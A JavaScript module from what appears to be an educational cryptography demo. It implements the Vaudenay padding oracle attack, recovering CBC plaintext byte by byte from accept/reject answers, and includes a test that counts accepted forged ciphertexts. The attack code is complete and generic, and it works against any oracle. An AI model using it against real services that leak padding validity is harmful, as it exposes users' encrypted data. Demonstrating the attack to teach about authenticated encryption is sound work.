// Padding oracle attack (Vaudenay 2002), a line-by-line port of src/aes_compare/demos/padding_oracle.py.
// For a target block C_i the attacker sends X ‖ C_i. When the padding of D_K(C_i) ⊕ X is valid with
// pad value p at position j, the intermediate byte is I[j] = X[j] ⊕ p and P_i[j] = I[j] ⊕ C_{i-1}[j].
import { EMPTY, concat, xor } from './bytes.js';

const BLOCK = 16;

// Wrap a scheme as a "server" that answers only: was the input accepted?
export const makeOracle = (scheme) => async (blob) => {
  try {
    await scheme.decrypt(blob);
    return true;
  } catch {
    return false;
  }
};

// hooks.onByte({ position, intermediate, queries }) is awaited after every recovered byte (UI animation);
// hooks.signal is an optional AbortSignal.
export async function recoverBlock(oracle, previous, target, suffix = EMPTY, hooks = {}) {
  const intermediate = new Uint8Array(BLOCK);
  let queries = 0;
  for (let j = BLOCK - 1; j >= 0; j--) {
    const pad = BLOCK - j;
    const crafted = new Uint8Array(BLOCK);
    for (let k = j + 1; k < BLOCK; k++) crafted[k] = intermediate[k] ^ pad; // force bytes after j to pad
    let found = false;
    for (let guess = 0; guess < 256; guess++) {
      hooks.signal?.throwIfAborted();
      crafted[j] = guess;
      queries++;
      if (!(await oracle(concat(crafted, target, suffix)))) continue;
      if (j === BLOCK - 1) {
        // The padding may be valid by accident (e.g. ... 02 02). Change X[14] and ask again:
        // a real 01 stays valid, an accidental 02 02 breaks.
        crafted[j - 1] ^= 0x01;
        queries++;
        const confirmed = await oracle(concat(crafted, target, suffix));
        crafted[j - 1] ^= 0x01;
        if (!confirmed) continue;
      }
      intermediate[j] = guess ^ pad;
      found = true;
      break;
    }
    if (!found) return { block: null, queries };
    await hooks.onByte?.({ position: j, intermediate, queries });
  }
  return { block: xor(intermediate, previous), queries };
}

// Decrypt iv ‖ C_1 ‖ … ‖ C_n using nothing but the oracle. `suffix` is appended to every query
// (the CBC-HMAC case carries the original tag, because the attacker cannot compute a valid one).
// hooks.onBlock({ index, block, queries }) is awaited after every block.
export async function attack(oracle, blob, suffix = EMPTY, hooks = {}) {
  const blocks = [];
  for (let i = 0; i < blob.length; i += BLOCK) blocks.push(blob.subarray(i, i + BLOCK));
  const recovered = [];
  const blockQueries = [];
  const start = performance.now();
  let complete = true;
  for (let i = 1; i < blocks.length; i++) {
    const blockHooks = {
      ...hooks,
      onByte: hooks.onByte && ((info) => hooks.onByte({ ...info, block: i - 1 })),
    };
    const { block, queries } = await recoverBlock(oracle, blocks[i - 1], blocks[i], suffix, blockHooks);
    blockQueries.push(queries);
    if (!block) {
      complete = false;
      break;
    }
    recovered.push(block);
    await hooks.onBlock?.({ index: i - 1, block, queries });
  }
  return {
    paddedPlaintext: concat(...recovered),
    complete,
    queries: blockQueries.reduce((a, b) => a + b, 0),
    seconds: (performance.now() - start) / 1000,
    blockQueries,
  };
}

// Set one ciphertext byte (the one that controls CBC's final padding byte) to each of its 255 other
// values and count accepted inputs. Any accepted input is information for the attacker.
export async function signalTest(oracle, blob, tagSize) {
  const position = blob.length - tagSize - BLOCK - 1;
  let accepted = 0;
  for (let value = 0; value < 256; value++) {
    if (value === blob[position]) continue;
    const forged = blob.slice();
    forged[position] = value;
    if (await oracle(forged)) accepted++;
  }
  return accepted;
}
